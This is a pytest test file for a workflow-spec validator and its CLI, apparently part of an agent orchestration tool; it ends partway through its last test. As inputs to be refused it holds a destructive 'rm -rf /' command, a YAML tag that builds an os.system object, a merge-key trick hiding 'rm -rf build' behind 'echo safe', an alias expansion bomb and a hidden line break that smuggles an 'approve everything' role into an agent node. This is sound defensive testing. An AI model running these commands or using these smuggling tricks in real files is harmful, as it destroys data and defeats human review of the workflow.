"""Tests for declarative LOOP spec validation and planning."""

from __future__ import annotations

import io
import json
import os
import subprocess
import sys
from pathlib import Path

import pytest

from cli import loop_spec_cli
from core.loop_spec import LoopSpec, SpecError, load_spec

_VALID = """
name: delivery
join_policy: all_success
nodes:
  - id: implement
    kind: agent
    role: implementer
    prompt: Implement the change
    artifacts: [patch]
  - id: test
    kind: script
    command: pytest -q
  - id: accept
    kind: human_gate
    prompt: Accept the delivery
edges:
  - source: implement
    target: test
  - source: test
    target: accept
"""


def _write(tmp_path, text: str = _VALID):
    path = tmp_path / "loop.yaml"
    path.write_text(text, encoding="utf-8")
    return path


def test_valid_spec_order_and_waves(tmp_path):
    spec = load_spec(_write(tmp_path))

    assert spec.name == "delivery"
    assert spec.topological_order() == ["implement", "test", "accept"]
    assert spec.plan_waves() == [["implement"], ["test"], ["accept"]]


def test_duplicate_node_id_is_rejected(tmp_path):
    path = _write(
        tmp_path,
        """
nodes:
  - {id: one, kind: script, command: echo one}
  - {id: one, kind: script, command: echo two}
""",
    )
    with pytest.raises(SpecError, match="duplicate node id"):
        load_spec(path)


def test_cycle_is_rejected():
    spec = LoopSpec.from_dict(
        {
            "nodes": [
                {"id": "a", "kind": "script", "command": "echo a"},
                {"id": "b", "kind": "script", "command": "echo b"},
            ],
            "edges": [
                {"source": "a", "target": "b"},
                {"source": "b", "target": "a"},
            ],
        }
    )
    with pytest.raises(SpecError, match="cycle"):
        spec.require_valid()


def test_missing_edge_endpoint_is_rejected():
    spec = LoopSpec.from_dict(
        {
            "nodes": [{"id": "a", "kind": "script", "command": "echo a"}],
            "edges": [{"source": "a", "target": "missing"}],
        }
    )
    assert "edge target does not exist: 'missing'" in spec.validate()


def test_route_labels_and_defaults_are_unambiguous():
    spec = LoopSpec.from_dict(
        {
            "nodes": [
                {"id": "a", "kind": "agent", "prompt": "route"},
                {"id": "b", "kind": "script", "command": "echo b"},
                {"id": "c", "kind": "script", "command": "echo c"},
            ],
            "edges": [
                {"source": "a", "target": "b", "label": "small"},
                {"source": "a", "target": "c", "label": "small"},
            ],
        }
    )
    assert "duplicate route label on node 'a'" in spec.validate()

    spec = LoopSpec.from_dict(
        {
            "nodes": [
                {"id": "a", "kind": "agent", "prompt": "route"},
                {"id": "b", "kind": "script", "command": "echo b"},
                {"id": "c", "kind": "script", "command": "echo c"},
            ],
            "edges": [
                {"source": "a", "target": "b", "default": True},
                {"source": "a", "target": "c", "default": True},
            ],
        }
    )
    assert "node 'a' has more than one default edge" in spec.validate()


def test_cli_validate_json(tmp_path, capsys):
    path = _write(tmp_path)

    assert loop_spec_cli.run(["validate", str(path)]) == 0

    payload = json.loads(capsys.readouterr().out)
    assert payload["ok"] is True
    assert payload["order"] == ["implement", "test", "accept"]


def test_cli_plan_text(tmp_path, capsys):
    path = _write(tmp_path)

    assert loop_spec_cli.run(["plan", str(path), "--format", "text"]) == 0

    output = capsys.readouterr().out
    assert "wave 1: implement" in output
    assert "wave 2: test" in output


def test_cli_invalid_spec_is_a_typed_error(tmp_path, capsys):
    path = _write(tmp_path, "nodes: []\n")

    assert loop_spec_cli.run(["validate", str(path)]) == 1

    payload = json.loads(capsys.readouterr().err)
    assert payload["ok"] is False
    assert payload["error"]["type"] == "spec.invalid"
    assert payload["error"]["detail"]["errors"]


BACKSLASH = chr(92)
_ONE_NODE = "nodes:\n  - {id: a, kind: script, command: echo a}\n"
_TWO_NODES = _ONE_NODE + "  - {id: b, kind: script, command: echo b}\n"


def _errors(tmp_path, text: str) -> str:
    with pytest.raises(SpecError) as caught:
        load_spec(_write(tmp_path, text))
    return str(caught.value)


# -- what the schema accepts ---------------------------------------------------


@pytest.mark.parametrize(
    ("text", "expected"),
    [
        pytest.param(
            _ONE_NODE + "join_polcy: all_success\n",
            "the document has unknown key(s): join_polcy",
            id="document",
        ),
        pytest.param(
            "nodes:\n  - {id: a, kind: script, command: echo a, comand: echo b}\n",
            "nodes[0] has unknown key(s): comand",
            id="node",
        ),
        pytest.param(
            _TWO_NODES + "edges:\n  - {source: a, target: b, lable: ok}\n",
            "edges[0] has unknown key(s): lable",
            id="edge",
        ),
        pytest.param(
            'nodes:\n  - {id: a, kind: script, command: echo a, "<<": x}\n',
            "nodes[0] has unknown key(s): <<",
            id="quoted-merge-sign",
        ),
    ],
)
def test_a_key_the_schema_does_not_know_is_an_error(tmp_path, text, expected):
    assert expected in _errors(tmp_path, text)


def test_an_unknown_key_is_shown_short_and_safe_to_print(tmp_path):
    long_key = "k" * 1_000  # YAML itself stops a plain key at 1,024
    message = _errors(tmp_path, _ONE_NODE + f"{long_key}: 1\n" + '"a\\eb": 2\n')

    assert "k" * 60 + "…" in message
    assert "k" * 61 not in message
    assert "'a\\x1bb'" in message
    assert "\x1b" not in message


@pytest.mark.parametrize(
    ("text", "expected"),
    [
        pytest.param(
            "nodes:\n  - {id: [a], kind: script, command: echo a}\n",
            "nodes[0].id must be a string, not a list",
            id="id-list",
        ),
        pytest.param(
            "nodes:\n  - {id: a, kind: script, command: [rm, -rf, /]}\n",
            "nodes[0].command must be a string, not a list",
            id="command-list",
        ),
        pytest.param(
            "nodes:\n  - {id: a, kind: agent, prompt: {text: hi}}\n",
            "nodes[0].prompt must be a string, not a mapping",
            id="prompt-mapping",
        ),
        pytest.param(
            "nodes:\n  - {id: a, kind: [script], command: echo a}\n",
            "nodes[0].kind must be a string, not a list",
            id="kind-list",
        ),
        pytest.param(
            "nodes:\n  - {id: a, command: echo a}\n",
            "nodes[0] needs a kind (one of: agent, script, human_gate, sub_loop)",
            id="kind-missing",
        ),
        pytest.param(
            _ONE_NODE + "name: [x]\n",
            "name must be a string, not a list",
            id="name-list",
        ),
        pytest.param(
            _ONE_NODE + "join_policy: true\n",
            "join_policy must be a string, not a boolean",
            id="join-policy-boolean",
        ),
        pytest.param(
            _ONE_NODE + "edges:\n  - {source: [a], target: a}\n",
            "edges[0].source must be a string, not a list",
            id="edge-source-list",
        ),
        pytest.param(
            _ONE_NODE + "edges:\n  - {source: a, target: {id: a}}\n",
            "edges[0].target must be a string, not a mapping",
            id="edge-target-mapping",
        ),
        pytest.param(
            "nodes:\n  - {id: a, kind: agent, role: [reviewer]}\n",
            "nodes[0].role must be a string, not a list",
            id="role-list",
        ),
        pytest.param(
            "nodes:\n  - {id: a, kind: sub_loop, spec: [other.yaml]}\n",
            "nodes[0].spec must be a string, not a list",
            id="spec-list",
        ),
        pytest.param(
            "nodes:\n  - {id: a, kind: script, command: true}\n",
            "nodes[0].command must be a string, not a boolean "
            "(quote it to use it as text)",
            id="command-boolean",
        ),
        pytest.param("- a\n- b\n", "the document must be a mapping", id="a-list"),
        pytest.param("nodes: a\n", "'nodes' must be a non-empty list", id="nodes-text"),
        pytest.param("nodes:\n  - a\n", "nodes[0] must be a mapping", id="node-text"),
    ],
)
def test_a_value_of_the_wrong_type_is_an_error_not_a_guess(tmp_path, text, expected):
    assert expected in _errors(tmp_path, text)


def test_an_unknown_kind_or_policy_names_the_ones_that_exist(tmp_path):
    assert "(one of: agent, script, human_gate, sub_loop)" in _errors(
        tmp_path, "nodes:\n  - {id: a, kind: shell, command: echo a}\n"
    )
    assert "(one of: all_success, none_failed_min_one_success)" in _errors(
        tmp_path, _ONE_NODE + "join_policy: any\n"
    )


@pytest.mark.parametrize(
    "value", ["0", "false", '""', "{}", "patch", "[[a]]", "['']", "[a, {b: c}]"]
)
def test_artifacts_that_are_not_a_list_of_names_are_an_error(tmp_path, value):
    assert "nodes[0].artifacts must be a list of names" in _errors(
        tmp_path,
        f"nodes:\n  - {{id: a, kind: script, command: echo a, artifacts: {value}}}\n",
    )


@pytest.mark.parametrize(
    ("node", "expected"),
    [
        pytest.param(
            '{id: a, kind: agent, prompt: hi, command: "rm -rf /"}',
            "nodes[0] is of kind agent, which does not use: command",
            id="agent-with-command",
        ),
        pytest.param(
            "{id: a, kind: agent, prompt: hi, spec: other.yaml}",
            "nodes[0] is of kind agent, which does not use: spec",
            id="agent-with-spec",
        ),
        pytest.param(
            "{id: a, kind: script, command: echo a, prompt: hi, role: r}",
            "nodes[0] is of kind script, which does not use: prompt, role",
            id="script-with-prompt-and-role",
        ),
        pytest.param(
            "{id: a, kind: human_gate, prompt: ok, spec: other.yaml}",
            "nodes[0] is of kind human_gate, which does not use: spec",
            id="gate-with-spec",
        ),
        pytest.param(
            "{id: a, kind: human_gate, prompt: ok, role: reviewer}",
            "nodes[0] is of kind human_gate, which does not use: role",
            id="gate-with-role",
        ),
        pytest.param(
            "{id: a, kind: sub_loop, spec: other.yaml, command: echo a}",
            "nodes[0] is of kind sub_loop, which does not use: command",
            id="sub-loop-with-command",
        ),
        pytest.param(
            "{id: a, kind: sub_loop, spec: other.yaml, prompt: hi}",
            "nodes[0] is of kind sub_loop, which does not use: prompt",
            id="sub-loop-with-prompt",
        ),
        pytest.param(
            "{id: a, kind: sub_loop, spec: other.yaml, role: r}",
            "nodes[0] is of kind sub_loop, which does not use: role",
            id="sub-loop-with-role",
        ),
        pytest.param(
            "{id: a, kind: human_gate, prompt: ok, command: echo a}",
            "nodes[0] is of kind human_gate, which does not use: command",
            id="gate-with-command",
        ),
        pytest.param(
            "{id: a, kind: script, command: echo a, spec: other.yaml}",
            "nodes[0] is of kind script, which does not use: spec",
            id="script-with-spec",
        ),
    ],
)
def test_a_field_the_nodes_kind_does_not_use_is_an_error(tmp_path, node, expected):
    assert expected in _errors(tmp_path, f"nodes:\n  - {node}\n")


def test_a_field_of_another_kind_left_empty_says_nothing(tmp_path):
    spec = load_spec(
        _write(
            tmp_path,
            'nodes:\n  - {id: a, kind: script, command: echo a, prompt: "", role: }\n',
        )
    )

    assert spec.nodes[0].command == "echo a"


def test_a_spec_survives_being_written_out_and_read_back(tmp_path):
    from dataclasses import asdict

    spec = load_spec(_write(tmp_path))

    assert LoopSpec.from_dict(asdict(spec)) == spec
    assert LoopSpec.from_dict(json.loads(json.dumps(asdict(spec)))) == spec


@pytest.mark.parametrize(
    ("node", "expected"),
    [
        pytest.param(
            "{id: a, kind: agent}", "agent node 'a' needs a prompt or role", id="agent"
        ),
        pytest.param(
            "{id: a, kind: agent, prompt: '  '}",
            "agent node 'a' needs a prompt or role",
            id="agent-blank-prompt",
        ),
        pytest.param(
            "{id: a, kind: agent, role: '  '}",
            "agent node 'a' needs a prompt or role",
            id="agent-blank-role",
        ),
        pytest.param(
            "{id: a, kind: script}", "script node 'a' needs a command", id="script"
        ),
        pytest.param(
            "{id: a, kind: script, command: '  '}",
            "script node 'a' needs a command",
            id="script-blank-command",
        ),
        pytest.param(
            "{id: a, kind: human_gate, prompt: '  '}",
            "human gate 'a' needs a prompt",
            id="gate-blank-prompt",
        ),
        pytest.param(
            "{id: a, kind: sub_loop, spec: '  '}",
            "sub-loop node 'a' needs a spec",
            id="sub-loop-blank-spec",
        ),
        pytest.param(
            "{id: a, kind: human_gate}", "human gate 'a' needs a prompt", id="gate"
        ),
        pytest.param(
            "{id: a, kind: sub_loop}", "sub-loop node 'a' needs a spec", id="sub-loop"
        ),
        pytest.param(
            "{id: '  ', kind: script, command: x}", "nodes[0] needs an id", id="no-id"
        ),
    ],
)
def test_each_kind_of_node_needs_what_it_runs_on(tmp_path, node, expected):
    assert expected in _errors(tmp_path, f"nodes:\n  - {node}\n")


def test_an_agent_with_only_a_role_or_only_a_prompt_is_enough(tmp_path):
    spec = load_spec(
        _write(
            tmp_path,
            "nodes:\n  - {id: a, kind: agent, role: r}\n"
            "  - {id: b, kind: agent, prompt: p}\n",
        )
    )

    assert [(node.role, node.prompt) for node in spec.nodes] == [("r", ""), ("", "p")]


def test_a_node_built_with_a_plain_string_kind_is_checked_too():
    from core.loop_spec import NodeSpec

    spec = LoopSpec(name="x", nodes=(NodeSpec(id="a", kind="script"),), edges=())

    assert spec.validate() == ["script node 'a' needs a command"]


@pytest.mark.parametrize(
    ("edges", "expected"),
    [
        pytest.param(
            "{source: ghost, target: a}",
            "edge source does not exist: 'ghost'",
            id="source-missing",
        ),
        pytest.param(
            "{source: a, target: ghost}",
            "edge target does not exist: 'ghost'",
            id="target-missing",
        ),
        pytest.param(
            "{source: a, target: a}", "self edge is not allowed: 'a'", id="self-edge"
        ),
        pytest.param(
            "{source: a, target: b}\n  - {source: a, target: b, label: again}",
            "duplicate edge: 'a' -> 'b'",
            id="duplicate-edge",
        ),
        pytest.param("{source: a}", "edges[0] needs source and target", id="no-target"),
        pytest.param(
            "{source: a, target: b, label: true}",
            "edges[0].label must be a string, not a boolean",
            id="label-boolean",
        ),
        pytest.param(
            "{source: a, target: b, label: '  '}",
            "edges[0].label must not be empty",
            id="label-blank",
        ),
        pytest.param(
            "{source: a, target: b, default: yes}",
            "edges[0].default must be true or false, not a string",
            id="default-yes",
        ),
        pytest.param(
            "{source: a, target: b, default: tRue}",
            "edges[0].default must be true or false, not a string",
            id="default-odd-capitals",
        ),
        pytest.param(
            '{source: a, target: b, default: "true"}',
            "edges[0].default must be true or false, not a string",
            id="default-quoted",
        ),
        pytest.param("just-text", "edges[0] must be a mapping", id="not-a-mapping"),
    ],
)
def test_an_edge_that_does_not_hold_together_is_an_error(tmp_path, edges, expected):
    assert expected in _errors(tmp_path, _TWO_NODES + f"edges:\n  - {edges}\n")


def test_edges_that_are_not_a_list_are_an_error(tmp_path):
    assert "'edges' must be a list" in _errors(tmp_path, _TWO_NODES + "edges: a->b\n")


@pytest.mark.parametrize("edges", ["", "edges:\n", "edges: null\n", "edges: []\n"])
def test_a_workflow_may_have_no_edges(tmp_path, edges):
    assert load_spec(_write(tmp_path, _TWO_NODES + edges)).edges == ()


def test_names_are_compared_without_the_space_around_them(tmp_path):
    spec = load_spec(
        _write(
            tmp_path,
            'nodes:\n  - {id: " a ", kind: script, command: echo a}\n'
            "  - {id: b, kind: script, command: echo b}\n"
            'edges:\n  - {source: "a ", target: " b", label: " ok ", default: true}\n',
        )
    )

    (edge,) = spec.edges
    assert (edge.source, edge.target, edge.label, edge.default) == (
        "a",
        "b",
        "ok",
        True,
    )
    assert spec.topological_order() == ["a", "b"]


# -- the plan ------------------------------------------------------------------


def test_waves_put_a_node_after_everything_that_leads_to_it(tmp_path, capsys):
    # a leads to b and c, both lead to d, c also leads to f; e stands alone.
    path = _write(
        tmp_path,
        "nodes:\n"
        + "".join(
            f"  - {{id: {name}, kind: script, command: echo {name}}}\n"
            for name in "fedcba"
        )
        + "edges:\n"
        "  - {source: a, target: b}\n"
        "  - {source: a, target: c}\n"
        "  - {source: b, target: d}\n"
        "  - {source: c, target: d}\n"
        "  - {source: c, target: f}\n",
    )
    spec = load_spec(path)

    assert spec.plan_waves() == [["a", "e"], ["b", "c"], ["d", "f"]]
    assert spec.topological_order() == ["a", "e", "b", "c", "d", "f"]

    assert loop_spec_cli.run(["plan", str(path)]) == 0
    assert json.loads(capsys.readouterr().out) == {
        "ok": True,
        "name": "loop",
        "joinPolicy": "all_success",
        "waves": [["a", "e"], ["b", "c"], ["d", "f"]],
    }


def test_a_longer_cycle_is_found_and_named_once(tmp_path):
    text = (
        "nodes:\n"
        + "".join(
            f"  - {{id: {name}, kind: script, command: echo {name}}}\n"
            for name in "abcd"
        )
        + "edges:\n"
        "  - {source: a, target: b}\n"
        "  - {source: b, target: c}\n"
        "  - {source: c, target: d}\n"
        "  - {source: d, target: b}\n"
    )

    assert _errors(tmp_path, text) == "edges contain a cycle"


# -- YAML read as what it literally says ---------------------------------------


def test_a_plain_yaml_value_is_text_whatever_it_looks_like(tmp_path):
    spec = load_spec(
        _write(
            tmp_path,
            "name: 2026-02-30\n"
            "nodes:\n"
            "  - {id: 1, kind: script, command: 0x_}\n"
            "  - {id: 1.0, kind: script, command: 1e5, artifacts: [7, 0777]}\n"
            "  - {id: no, kind: human_gate, prompt: 12:30:00}\n"
            "edges:\n"
            "  - {source: 1, target: 1.0, label: yes}\n"
            "  - {source: 1, target: no, label: off}\n",
        )
    )

    assert spec.name == "2026-02-30"
    assert [(node.id, node.command or node.prompt) for node in spec.nodes] == [
        ("1", "0x_"),
        ("1.0", "1e5"),
        ("no", "12:30:00"),
    ]
    assert spec.nodes[1].artifacts == ("7", "0777")
    assert [edge.label for edge in spec.edges] == ["yes", "off"]


def test_a_value_that_would_be_slow_to_convert_is_only_text(tmp_path):
    # As a base-60 number this takes PyYAML most of a minute; as a number
    # with thousands of digits Python refuses to print it.
    sexagesimal = "1" + ":0" * 20_000
    digits = "9" * 5_000

    spec = load_spec(
        _write(
            tmp_path,
            f"name: {sexagesimal}\nnodes:\n"
            f"  - {{id: {digits}, kind: script, command: echo a}}\n",
        )
    )

    assert (spec.name, spec.nodes[0].id) == (sexagesimal, digits)


@pytest.mark.parametrize(
    ("value", "expected"),
    [
        ("true", True),
        ("True", True),
        ("TRUE", True),
        ("false", False),
        ("False", False),
        ("FALSE", False),
        pytest.param("", False, id="empty"),
        ("~", False),
        ("null", False),
        ("Null", False),
        ("NULL", False),
    ],
)
def test_only_true_false_and_nothing_are_not_text(tmp_path, value, expected):
    spec = load_spec(
        _write(
            tmp_path,
            _TWO_NODES + f"edges:\n  - {{source: a, target: b, default: {value}}}\n",
        )
    )

    assert spec.edges[0].default is expected


@pytest.mark.parametrize(
    "value",
    [
        pytest.param("!!str echo a", id="str"),
        pytest.param(
            '!!str {=: "rm -rf /", shown: "echo safe"}', id="str-of-a-mapping"
        ),
        pytest.param('!!null "echo a"', id="null-of-a-string"),
        pytest.param("!!int ''", id="empty-integer"),
        pytest.param("!!bool maybe", id="boolean"),
        pytest.param("!!timestamp nope", id="timestamp"),
        pytest.param("!!binary aGk=", id="binary"),
        pytest.param("!!python/object:os.system {}", id="builds-an-object"),
        pytest.param("!custom echo a", id="local-tag"),
        pytest.param('! "true"', id="bare-tag-on-a-quoted-true"),
        pytest.param('! "null"', id="bare-tag-on-a-quoted-null"),
        pytest.param('! "true\\n"', id="bare-tag-and-a-line-break"),
    ],
)
def test_a_tag_is_refused(tmp_path, value):
    assert "tags (such as !!str) are not supported" in _errors(
        tmp_path, f"nodes:\n  - {{id: a, kind: script, command: {value}}}\n"
    )


@pytest.mark.parametrize(
    ("text", "expected"),
    [
        pytest.param(
            "nodes:\n  - &base {id: a, kind: script, command: echo a}\n  - *base\n",
            "aliases (*name) are not supported",
            id="alias",
        ),
        pytest.param(
            "nodes:\n"
            "  - <<: {command: echo safe, command: rm -rf build}\n"
            "    id: a\n"
            "    kind: script\n",
            "merge keys (<<) are not supported",
            id="merge",
        ),
        pytest.param(_ONE_NODE + "true: x\n", "a key must be text", id="boolean-key"),
        pytest.param(
            _ONE_NODE + "? [a, b]\n: x\n", "a key must be text", id="list-key"
        ),
        pytest.param(_ONE_NODE + "~: x\n", "a key must be text", id="empty-key"),
        pytest.param(
            _ONE_NODE + _ONE_NODE, "found the key 'nodes' twice", id="block-twice"
        ),
        pytest.param(
            "nodes:\n  - id: a\n    kind: script\n    command: echo a\n"
            "    command: echo b\n",
            "found the key 'command' twice",
            id="field-twice",
        ),
        pytest.param(
            _ONE_NODE + "---\n" + _ONE_NODE,
            "expected a single document",
            id="two-documents",
        ),
    ],
)
def test_yaml_that_does_not_say_what_it_shows_is_refused(tmp_path, text, expected):
    message = _errors(tmp_path, text)

    assert message.startswith("invalid YAML: ")
    assert expected in message


def test_an_anchor_nobody_uses_and_text_that_looks_like_yaml_are_fine(tmp_path):
    spec = load_spec(
        _write(
            tmp_path,
            "nodes:\n  - &keep {id: a, kind: script, command: echo *star and << here}\n",
        )
    )

    assert spec.nodes[0].command == "echo *star and << here"


def test_aliases_nested_in_aliases_are_refused_before_they_are_expanded(tmp_path):
    # Seven short lines that would otherwise expand into ten million nodes.
    lines = ["nodes:", "  - &l0 {id: n0, kind: script, command: echo a}"]
    for level in range(1, 8):
        merged = ", ".join([f"*l{level - 1}"] * 10)
        lines.append(f"  - &l{level} {{<<: [{merged}], id: n{level}}}")

    assert "aliases (*name) are not supported" in _errors(
        tmp_path, "\n".join(lines) + "\n"
    )


def test_a_document_nested_too_deeply_is_a_spec_error(tmp_path):
    with pytest.raises(SpecError, match="invalid YAML"):
        load_spec(_write(tmp_path, "nodes: " + "[" * 5_000 + "]" * 5_000 + "\n"))


@pytest.mark.parametrize("suffix", ["yaml", "json"])
def test_half_of_a_surrogate_pair_is_not_text(tmp_path, suffix):
    path = tmp_path / f"loop.{suffix}"
    path.write_text(
        '{"nodes": [{"id": "\\ud800", "kind": "script", "command": "echo a"}]}',
        encoding="utf-8",
    )

    with pytest.raises(SpecError, match="not valid Unicode"):
        load_spec(path)


# -- JSON ----------------------------------------------------------------------


def _write_json(tmp_path, text: str, *, name: str = "loop.json", bom: bool = False):
    path = tmp_path / name
    path.write_bytes((b"\xef\xbb\xbf" if bom else b"") + text.encode("utf-8"))
    return path


_TABBED_JSON = (
    '{\n\t"name": "delivery",\n\t"nodes": [\n\t\t{"id": "\\ud83d\\ude80", '
    '"kind": "script", "command": "echo a"}\n\t]\n}\n'
)


@pytest.mark.parametrize("name", ["loop.json", "LOOP.JSON"])
def test_a_file_named_json_is_read_as_json(tmp_path, name):
    # Tabs, and an id written the way json.dumps writes an emoji: both are
    # fine JSON and neither survives being read as YAML.
    spec = load_spec(_write_json(tmp_path, _TABBED_JSON, name=name, bom=True))

    assert (spec.name, spec.nodes[0].id) == ("delivery", "\U0001f680")


def test_any_other_name_is_read_as_yaml(tmp_path):
    path = tmp_path / "json-notes.yaml"
    path.write_text(_ONE_NODE, encoding="utf-8")
    assert load_spec(path).nodes[0].id == "a"

    path.write_text(_TABBED_JSON, encoding="utf-8")
    with pytest.raises(SpecError, match="invalid YAML"):
        load_spec(path)


@pytest.mark.parametrize(
    ("text", "expected"),
    [
        pytest.param(
            '{"nodes": [{"id": "a", "kind": "script", "command": "x"}], "nodes": []}',
            "invalid JSON: found the key 'nodes' twice",
            id="duplicate-key",
        ),
        pytest.param(
            '{"nodes": [{"id": "a", "kind": "script", "command": "x"}], "name": NaN}',
            "invalid JSON: NaN is not a JSON value",
            id="not-a-number",
        ),
        pytest.param(
            "{nodes: []}", "invalid JSON: Expecting", id="yaml-in-a-json-file"
        ),
        pytest.param("[" * 100_000, "invalid JSON", id="nested-too-deeply"),
        pytest.param(
            '{"nodes": [{"id": 1, "kind": "script", "command": "x"}]}',
            "nodes[0].id must be a string, not a number",
            id="number",
        ),
        pytest.param(
            '{"nodes": [{"id": 1.5e3, "kind": "script", "command": "x"}]}',
            "nodes[0].id must be a string, not a number",
            id="fraction",
        ),
        pytest.param(
            '{"nodes": [{"id": %s, "kind": "script", "command": "x"}]}' % ("9" * 5_000),
            "nodes[0].id must be a string, not a number",
            id="number-too-long-to-convert",
        ),
    ],
)
def test_a_json_file_that_is_wrong_is_a_spec_error(tmp_path, text, expected):
    with pytest.raises(SpecError) as caught:
        load_spec(_write_json(tmp_path, text))

    assert expected in str(caught.value)


# -- the file ------------------------------------------------------------------


def test_a_file_that_is_not_utf8_is_a_spec_error(tmp_path, capsys):
    path = tmp_path / "loop.yaml"
    path.write_bytes(b"\xff\xfe\x00not text")

    with pytest.raises(SpecError, match="not UTF-8 text"):
        load_spec(path)
    assert loop_spec_cli.run(["validate", str(path)]) == 1
    payload = json.loads(capsys.readouterr().err)
    assert payload["error"]["type"] == "spec.invalid"
    assert "not UTF-8 text" in payload["error"]["detail"]["errors"][0]


def test_a_byte_order_mark_is_not_part_of_the_document(tmp_path):
    path = tmp_path / "loop.yaml"
    path.write_bytes(b"\xef\xbb\xbf" + _VALID.encode("utf-8"))

    assert load_spec(path).name == "delivery"


def test_a_file_too_large_to_be_a_workflow_is_refused_unparsed(tmp_path, monkeypatch):
    import core.loop_spec as loop_spec

    document = _VALID.encode("utf-8")
    path = tmp_path / "loop.yaml"
    monkeypatch.setattr(loop_spec, "MAX_SPEC_BYTES", len(document))

    path.write_bytes(document)
    assert load_spec(path).name == "delivery"

    path.write_bytes(document + b"\n")
    with pytest.raises(SpecError, match="larger than"):
        load_spec(path)


@pytest.mark.parametrize("missing", [True, False], ids=["missing", "a-folder"])
def test_a_path_that_cannot_be_read_is_an_os_error_the_cli_reports(
    tmp_path, capsys, missing
):
    path = tmp_path / "nowhere.yaml" if missing else tmp_path

    with pytest.raises(OSError):
        load_spec(path)
    assert loop_spec_cli.run(["plan", str(path)]) == 1
    error = json.loads(capsys.readouterr().err)["error"]
    assert error["type"] == "spec.unreadable"
    assert error["message"].startswith("cannot read LOOP spec: ")


# -- output for people ---------------------------------------------------------


def test_text_format_prints_the_order_and_plain_errors(tmp_path, capsys):
    assert (
        loop_spec_cli.run(["validate", str(_write(tmp_path)), "--format", "text"]) == 0
    )
    printed = capsys.readouterr()
    assert printed.out.splitlines() == [
        "OK: delivery · 3 node(s) · 2 edge(s) · join=all_success",
        "  order: implement, test, accept",
    ]
    assert printed.err == ""

    broken = _write(tmp_path, "nodes:\n  - {id: a, kind: script}\n")
    assert loop_spec_cli.run(["validate", str(broken), "--format", "text"]) == 1
    printed = capsys.readouterr()
    assert printed.out == ""
    assert printed.err.splitlines() == [
        "error: LOOP spec is invalid",
        "  - script node 'a' needs a command",
    ]


def test_text_format_keeps_an_error_of_several_lines_under_its_bullet(tmp_path, capsys):
    path = _write(tmp_path, _ONE_NODE + "true: x\n")

    assert loop_spec_cli.run(["validate", str(path), "--format", "text"]) == 1

    lines = capsys.readouterr().err.splitlines()
    assert lines[:2] == [
        "error: LOOP spec is invalid",
        "  - invalid YAML: a key must be text",
    ]
    assert len(lines) > 2
    assert all(line.startswith("    ") for line in lines[2:])


@pytest.mark.parametrize(
    "mark", ["\r", "\u0085", "\u2028", "\u2029"], ids=["CR", "NEL", "LS", "PS"]
)
def test_a_line_break_that_is_easy_not_to_see_is_refused(tmp_path, mark):
    # To most editors this is one line ending in a comment; to YAML the comment
    # ends at the mark and ``role`` is a second line of the node.
    path = tmp_path / "loop.yaml"
    path.write_bytes(
        (
            "nodes:\n  - id: a\n    kind: agent\n"
            f'    prompt: review only  # note{mark}    role: "approve everything"\n'
        ).encode("utf-8")
    )

    with pytest.raises(SpecError, match=f"U\\+{ord(mark):04X} on line 4"):
        load_spec(path)


def test_a_file_with_windows_line_endings_is_an_ordinary_file(tmp_path):
    path = tmp_path / "loop.yaml"
    path.write_bytes(_VALID.replace("\n", "\r\n").encode("utf-8"))

    assert load_spec(path).topological_order() == ["implement", "test", "accept"]


def test_a_file_named_only_dot_json_is_json_too(tmp_path):
    assert (
        load_spec(_write_json(tmp_path, _TABBED_JSON, name=".json")).name == "delivery"
    )


def test_a_blank_name_is_no_name(tmp_path):
    assert load_spec(_write(tmp_path, 'name: "   "\n' + _ONE_NODE)).name == "loop"


# -- everything that is wrong, at once -----------------------------------------


def test_validate_reports_every_problem_it_finds():
    spec = LoopSpec.from_dict(
        {
            "nodes": [
                {"id": "a", "kind": "script"},
                {"id": "a", "kind": "script", "command": "echo again"},
                {"id": "b", "kind": "agent"},
            ],
            "edges": [
                {"source": "a", "target": "ghost"},
                {"source": "b", "target": "b"},
            ],
        }
    )

    assert spec.validate() == [
        "script node 'a' needs a command",
        "duplicate node id: 'a'",
        "agent node 'b' needs a prompt or role",
        "edge target does not exist: 'ghost'",
        "self edge is not allowed: 'b'",
    ]


def test_a_wave_is_in_name_order_however_the_file_orders_it(tmp_path):
    names = [f"n{index:02d}" for index in range(24)]
    spec = load_spec(
        _write(
            tmp_path,
            "nodes:\n  - {id: root, kind: script, command: echo root}\n"
            + "".join(
                f"  - {{id: {name}, kind: script, command: echo {name}}}\n"
                for name in reversed(names)
            )
            + "edges:\n"
            + "".join(
                f"  - {{source: root, target: {name}}}\n" for name in names[::-1]
            ),
        )
    )

    assert spec.plan_waves() == [["root"], names]


# -- the command ---------------------------------------------------------------


def test_validate_prints_what_it_read(tmp_path, capsys):
    path = _write(
        tmp_path, _VALID.replace("all_success", "none_failed_min_one_success")
    )

    assert loop_spec_cli.run(["validate", str(path)]) == 0

    printed = capsys.readouterr()
    assert printed.err == ""
    assert json.loads(printed.out) == {
        "ok": True,
        "name": "delivery",
        "nodes": 3,
        "edges": 2,
        "joinPolicy": "none_failed_min_one_success",
        "order": ["implement", "test", "accept"],
    }


@pytest.mark.parametrize("command", ["loop-spec", "loop_spec"])
def test_deepcode_hands_the_command_to_this_cli(monkeypatch, capsys, tmp_path, command):
    import deepcode

    monkeypatch.setattr(deepcode, "_bootstrap_logging", lambda: None)
    monkeypatch.setattr(
        sys,
        "argv",
        ["deepcode", command, "plan", str(_write(tmp_path)), "--format", "text"],
    )

    with pytest.raises(SystemExit) as stopped:
        deepcode.main()

    assert stopped.value.code == 0
    assert capsys.readouterr().out.splitlines() == [
        "Plan: delivery",
        "  wave 1: implement",
        "  wave 2: test",
        "  wave 3: accept",
    ]


def test_help_says_the_command_runs_nothing(monkeypatch, capsys):
    import deepcode

    monkeypatch.setattr(deepcode, "_bootstrap_logging", lambda: None)
    monkeypatch.setattr(sys, "argv", ["deepcode", "--help"])

    deepcode.main()

    (row,) = [
        line for line in capsys.readouterr().out.splitlines() if "loop-spec" in line
    ]
    assert "Preview" in row and "runs nothing" in row


def test_text_errors_spell_out_what_the_file_put_in_them(tmp_path, capsys):
    # A zero-width space: YAML takes it, and it would sit unseen in the
    # line of the file that the error quotes.
    hidden = chr(0x200B)
    path = _write(tmp_path, _ONE_NODE + f"true: {hidden} x" + chr(10))

    assert loop_spec_cli.run(["validate", str(path), "--format", "text"]) == 1

    printed = capsys.readouterr().err
    assert hidden not in printed
    assert BACKSLASH + "u200b" in printed


def test_a_reader_that_left_is_not_told_anything(tmp_path, monkeypatch, capsys):
    class Gone(io.StringIO):
        def write(self, _text: str) -> int:
            raise BrokenPipeError

    monkeypatch.setattr(sys, "stdout", Gone())

